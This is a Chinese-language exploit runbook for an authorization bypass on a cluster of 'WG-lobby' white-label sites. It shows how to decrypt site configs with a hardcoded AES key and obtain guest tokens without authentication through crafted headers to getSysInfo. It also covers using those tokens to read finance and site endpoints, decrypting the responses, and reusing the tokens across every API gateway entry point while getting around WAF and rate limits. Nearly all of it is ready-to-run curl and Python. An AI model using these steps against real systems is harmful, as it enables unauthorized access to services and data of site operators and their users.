# WG-lobby 系 getSysInfo 未授权签发游客 token（header 维度）

> 定位：同系列站群按 siteCode 参数化，任一 API 网关入口均可复现。本条为 2026-11-02 在某白标站群上的实测形态；
> 旧形态（siteCode 走 query、siteCode=3080）见本条目早期记录，两者并存的优先用 header 形态。

## 0. 前置条件

1. 能直连 API 网关。**必须 `--noproxy '*'`**：本机默认代理到 ESA 域会在 TLS 握手阶段 EOF，误判成"站点挂了"。
2. 拿到 siteCode：可在 `/cocos/maintain-time-default.json` 等明文资源里直接读到，或从 config_data.json 解密结果中取。
3. 拿到 api_domain 清单：`/cocos/config_data.json` 为 base64 密文，AES-ECB，硬编码密钥 `thanks,pig4cloud`。

## 1. 解 config_data.json 取 api_domain（横向放大）

```bash
curl -sk --noproxy '*' "https://<portal_host>/cocos/config_data.json" -o cfg.enc
python3 - <<'EOF'
import base64
from Crypto.Cipher import AES
ct = base64.b64decode(open('cfg.enc','rb').read().strip())
pt = AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(ct)
print(pt[:400])
EOF
# 回显形如：{"siteBucketSwitchStatus":1,"api_domain":["https://<d1>","https://<d2>",...]}
```

同一份配置里通常还有 oss/h5/web 域名与 siteCode。10 入口属于同一 Go 网关、共用同一 token 池。

## 2. 未授权取游客 token（核心）

```bash
curl -sk --noproxy '*' \
  "https://<api_domain>/hall/api/gohal/getSysInfo?now=$(date +%s)&os_type=1" \
  -H 'x-data-mode: plain' \
  -H 'siteCode: <SC>' \
  -H 'currency: CNY' \
  -H "domain: <api_domain>" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
```

成功回显（HTTP 200，约 10KB / 131 字段）：

```json
{"code":1,"msg":"返回成功","time":1793600343,"data":{"token":"b2e3d672-9d88-47a7-81b4-9d7ffc62054f","registermode":3,"site_status":0,...}}
```

`data` 内含 member_reg_gift、withdraw 相关开关、inviter、auto_visitor_login_web 等站点级配置。
**判据：`code==1` 且 `data.token` 为非空 uuid。**

## 3. 阴性对照（证明是设备维度 token，不是公开常量）

去掉 `-H 'currency: CNY'` 重放，应得：

```json
{"err_code":410099,"code":-1,"msg":"The current device has been logged out, please log in again"}
```

3/3 稳定复现。缺 siteCode 同样被拒；两者必须同时给。

## 4. 持 token 读数据面

```bash
TOKEN=b2e3d672-9d88-47a7-81b4-9d7ffc62054f
curl -sk --noproxy '*' "https://<api_domain>/hall/api/finance/maxChargeRate" \
  -H 'x-data-mode: plain' -H 'siteCode: <SC>' -H 'currency: CNY' \
  -H "token: $TOKEN" -H "domain: <api_domain>"
```

返回 408B base64 密文，解密即得 `{"code":1,"data":{"chargeRate":"2","charge_rate":2,...}}`。

响应解密（同条目 #3 的模型）：

```python
import base64, hashlib
from Crypto.Cipher import AES
tok = "<token>"
key = hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18]
pt = AES.new(key.encode(), AES.MODE_CBC, b"5421698523412578").decrypt(base64.b64decode(ct))
print(pt.rstrip(b"\x00"))   # 响应为 PKCS7/ZeroPadding，按实际剥除
```

可继续的接口（均带 token，x-data-mode: plain 即可）：

| 接口 | 效果 |
|---|---|
| GET /hall/api/lobby/site/getSiteInfo | 200 / 3605B 站点信息 |
| GET /hall/api/finance/maxChargeRate | 加密费率，解出 chargeRate=2 |
| GET/POST /hall/api/**/getClientConfig | 客户端配置 |
| POST /hall/api/**/domainMatch | 域名匹配/备用线路 |

无 token 也能直接读：`GET /hall/api/lobby/webapi/h5/config/getInfo` → 200 / 2519B 站点 App 图标等配置。

## 5. 把 token 用在全部 api_domain 上

10 个入口返回同一 token，说明是同一网关多入口：把第 2 步的 Host/domain 头换成其余 api_domain 逐条复测，token 不变即可横向铺开（不同入口常有不同的 WAF/限速策略）。

## 6. 失败时常见原因

- **410099**：漏了 `currency` 头（或 siteCode 与域名不匹配）→ 补齐 device 维度头；换 currency 值（CNY/USD/…）可另开一池。
- **TLS handshake EOF / 连接重置**：走了本机代理 → 加 `--noproxy '*'`。
- **200 但 code:-1 或返回 SPA HTML**：api_domain 取错（拿到了 web 域名而非 api 网关），回到第 1 步重解配置。
- **token 立刻失效**：同一 siteCode+currency 的设备位被别的请求顶掉（token 是池化的），重取即可，但别并发抢同一位。